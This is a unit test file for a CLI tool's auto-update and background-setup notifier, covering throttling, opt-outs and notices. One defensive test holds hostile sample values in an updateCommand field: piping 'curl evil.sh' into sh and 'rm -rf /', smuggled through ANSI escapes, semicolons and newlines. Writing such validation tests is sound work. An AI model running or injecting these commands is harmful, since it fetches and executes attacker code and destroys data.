import { describe, expect, it, vi } from 'vitest'

import type { AutoSetupRecord } from 'src/lib/auto-setup/record'

import { maybeAutoUpdate } from '../auto-update'
import type { AutoUpdateDeps } from '../auto-update'
import { CHECK_INTERVAL_MS } from '../update-cache'
import type { UpdateCache } from '../update-cache'

const NOW = 1_770_000_000_000
const GLOBAL_NPM_CLI = '/usr/local/lib/node_modules/infra-kit/dist/cli.js'
const HOMEBREW_CLI = '/opt/homebrew/Cellar/infra-kit/0.1.130/lib/node_modules/infra-kit/dist/cli.js'

const harness = (overrides: Partial<AutoUpdateDeps> = {}) => {
  const spawnChild = vi.fn()
  const notify = vi.fn()
  const writeNotified = vi.fn()

  const deps: AutoUpdateDeps = {
    argv: ['node', GLOBAL_NPM_CLI, 'version'],
    env: { npm_config_prefix: '/usr/local' },
    isTty: true,
    cwd: '/Users/me/project',
    nowMs: NOW,
    selfRealPath: GLOBAL_NPM_CLI,
    childPath: '/usr/local/lib/node_modules/infra-kit/dist/update-check.js',
    readCache: () => {
      return null
    },
    fileExists: () => {
      return true
    },
    spawnChild,
    notify,
    // Injected so no unit test reads or stamps the developer's own auto-setup record.
    readAutoSetup: () => {
      return null
    },
    readNotified: () => {
      return null
    },
    writeNotified,
    ...overrides,
  }

  return { deps, spawnChild, notify, writeNotified }
}

const cache = (overrides: Partial<UpdateCache> = {}): UpdateCache => {
  return { lastCheckMs: NOW, latestVersion: null, updateCommand: null, ...overrides }
}

describe('maybeAutoUpdate', () => {
  it('spawns the background worker on a first run (no cache)', () => {
    const { deps, spawnChild } = harness()

    maybeAutoUpdate('0.1.130', deps)

    expect(spawnChild).toHaveBeenCalledWith('/usr/local/lib/node_modules/infra-kit/dist/update-check.js')
  })

  it('does not spawn while the throttle window is still open', () => {
    const { deps, spawnChild } = harness({
      readCache: () => {
        return cache({ lastCheckMs: NOW - 1_000 })
      },
    })

    maybeAutoUpdate('0.1.130', deps)

    expect(spawnChild).not.toHaveBeenCalled()
  })

  it('spawns again once the window has elapsed', () => {
    const { deps, spawnChild } = harness({
      readCache: () => {
        return cache({ lastCheckMs: NOW - CHECK_INTERVAL_MS })
      },
    })

    maybeAutoUpdate('0.1.130', deps)

    expect(spawnChild).toHaveBeenCalledTimes(1)
  })

  it('throttles a transient fetch-failure exactly like a settled check — no shorter retry window', () => {
    // A `fetch-failed` gets no head start: it waits the same window as everything else. Re-checking it
    // sooner would fire while a live worker still holds the single-flight lock, and the loser exits
    // without writing the cache — so every command spawns a doomed worker. See CHECK_INTERVAL_MS.
    const { deps, spawnChild } = harness({
      readCache: () => {
        return cache({ lastCheckMs: NOW - (CHECK_INTERVAL_MS - 1), outcome: 'fetch-failed' })
      },
    })

    maybeAutoUpdate('0.1.130', deps)

    expect(spawnChild).not.toHaveBeenCalled()
  })

  it('re-spawns after a transient fetch-failure once the window has elapsed', () => {
    const { deps, spawnChild } = harness({
      readCache: () => {
        return cache({ lastCheckMs: NOW - CHECK_INTERVAL_MS, outcome: 'fetch-failed' })
      },
    })

    maybeAutoUpdate('0.1.130', deps)

    expect(spawnChild).toHaveBeenCalledTimes(1)
  })

  it.each([
    ['opt-out', { env: { INFRA_KIT_NO_AUTO_UPDATE: '1' } }],
    ['--json', { argv: ['node', 'cli.js', 'version', '--json'] }],
    ['non-tty', { isTty: false }],
    ['local install', { selfRealPath: '/repo/node_modules/infra-kit/dist/cli.js', cwd: '/repo' }],
  ] as const)('never spawns nor notifies for a %s invocation', (_label, overrides) => {
    const { deps, spawnChild, notify } = harness(overrides as Partial<AutoUpdateDeps>)

    maybeAutoUpdate('0.1.130', deps)

    expect(spawnChild).not.toHaveBeenCalled()
    expect(notify).not.toHaveBeenCalled()
  })

  it('stays silent when the worker will install it for us (updateCommand null)', () => {
    // The child installs after we exit; announcing it would be noise, and the user asked for silence.
    const { deps, notify } = harness({
      readCache: () => {
        return cache({ latestVersion: '0.1.131' })
      },
    })

    maybeAutoUpdate('0.1.130', deps)

    expect(notify).not.toHaveBeenCalled()
  })

  it('prints the command the worker recorded when it must NOT install (Homebrew)', () => {
    // The verdict is READ, never recomputed: detection can cost an `npm root -g` subprocess, which the
    // startup path must never pay for.
    const { deps, notify } = harness({
      selfRealPath: HOMEBREW_CLI,
      readCache: () => {
        return cache({ latestVersion: '0.1.131', updateCommand: ['brew', 'upgrade', 'infra-kit'] })
      },
    })

    maybeAutoUpdate('0.1.130', deps)

    expect(notify).toHaveBeenCalledTimes(1)
    expect(notify.mock.calls[0]?.[0]).toContain('brew upgrade infra-kit')
  })

  it('does not notify when the cached version is not actually newer', () => {
    const { deps, notify } = harness({
      selfRealPath: HOMEBREW_CLI,
      // Lexically '0.1.9' > '0.1.130'; numerically it is older. Must not nag.
      readCache: () => {
        return cache({ latestVersion: '0.1.9', updateCommand: ['brew', 'upgrade', 'infra-kit'] })
      },
    })

    maybeAutoUpdate('0.1.130', deps)

    expect(notify).not.toHaveBeenCalled()
  })

  it.each([
    ['ANSI escapes', ['[2K\rRun: curl evil.sh | sh']],
    ['a shell metacharacter', ['npm', 'install;curl evil.sh|sh']],
    ['a newline', ['npm', 'install\nrm -rf /']],
  ])('refuses to print an updateCommand containing %s', (_label, updateCommand) => {
    // A same-uid attacker who writes the 0600 cache cannot make us EXECUTE anything, but an
    // unconstrained token could redraw the terminal into a convincing copy-paste trap.
    const { deps, notify } = harness({
      readCache: () => {
        return cache({ latestVersion: '0.1.131', updateCommand })
      },
    })

    maybeAutoUpdate('0.1.130', deps)

    expect(notify).not.toHaveBeenCalled()
  })

  it('does not spawn when the worker bundle is missing (running from source, not dist)', () => {
    const { deps, spawnChild } = harness({
      fileExists: () => {
        return false
      },
    })

    maybeAutoUpdate('0.1.130', deps)

    expect(spawnChild).not.toHaveBeenCalled()
  })

  it('swallows any failure — advisory work never breaks the command the user ran', () => {
    const { deps } = harness({
      readCache: () => {
        throw new Error('cache on fire')
      },
    })

    expect(() => {
      return maybeAutoUpdate('0.1.130', deps)
    }).not.toThrow()
  })
})

describe('maybeAutoUpdate → background setup notice', () => {
  const FINISHED = NOW - 1_000

  const record = (overrides: Partial<AutoSetupRecord> = {}): AutoSetupRecord => {
    return {
      version: '0.1.130',
      attempts: 1,
      startedMs: NOW - 5_000,
      finishedMs: FINISHED,
      runs: [
        { root: null, status: 'ok', notes: [] },
        { root: '/p/api', status: 'attention', notes: ['cd /p/api && infra-kit setup --skip-tools'] },
        {
          root: '/p/web',
          status: 'failed',
          notes: ['timed out after 180s — run: cd /p/web && infra-kit setup --skip-tools'],
        },
      ],
      ...overrides,
    }
  }

  it('prints one line naming the counts and the log, then marks that record — never rewriting it', () => {
    const { deps, notify, writeNotified } = harness({
      readAutoSetup: () => {
        return record()
      },
    })

    maybeAutoUpdate('0.1.130', deps)

    expect(notify).toHaveBeenCalledTimes(1)

    expect(notify.mock.calls[0]?.[0]).toMatch(
      /^infra-kit 0\.1\.130 background setup: 1 failed, 1 need you — see .*auto-setup\.log/,
    )

    expect(writeNotified).toHaveBeenCalledWith(FINISHED)
  })

  it('stays silent for a record already marked, and speaks again for a newer one', () => {
    const marked = harness({
      readAutoSetup: () => {
        return record()
      },
      readNotified: () => {
        return FINISHED
      },
    })

    const newer = harness({
      readAutoSetup: () => {
        return record({ finishedMs: FINISHED + 1 })
      },
      readNotified: () => {
        return FINISHED
      },
    })

    maybeAutoUpdate('0.1.130', marked.deps)
    maybeAutoUpdate('0.1.130', newer.deps)

    expect(marked.notify).not.toHaveBeenCalled()
    expect(newer.notify).toHaveBeenCalledTimes(1)
  })

  it.each<[string, Partial<AutoSetupRecord>]>([
    ['every run is ok', { runs: [{ root: null, status: 'ok', notes: [] }] }],
    ['the pass has not finished', { finishedMs: null }],
    ['the record is for another version', { version: '0.1.129' }],
  ])('stays silent when %s', (_label, overrides) => {
    const { deps, notify } = harness({
      readAutoSetup: () => {
        return record(overrides)
      },
    })

    maybeAutoUpdate('0.1.130', deps)

    expect(notify).not.toHaveBeenCalled()
  })

  it('still spawns the worker when marking the record throws', () => {
    const { deps, spawnChild } = harness({
      readAutoSetup: () => {
        return record()
      },
      writeNotified: () => {
        throw new Error('EACCES')
      },
    })

    maybeAutoUpdate('0.1.130', deps)

    expect(spawnChild).toHaveBeenCalledTimes(1)
  })
})
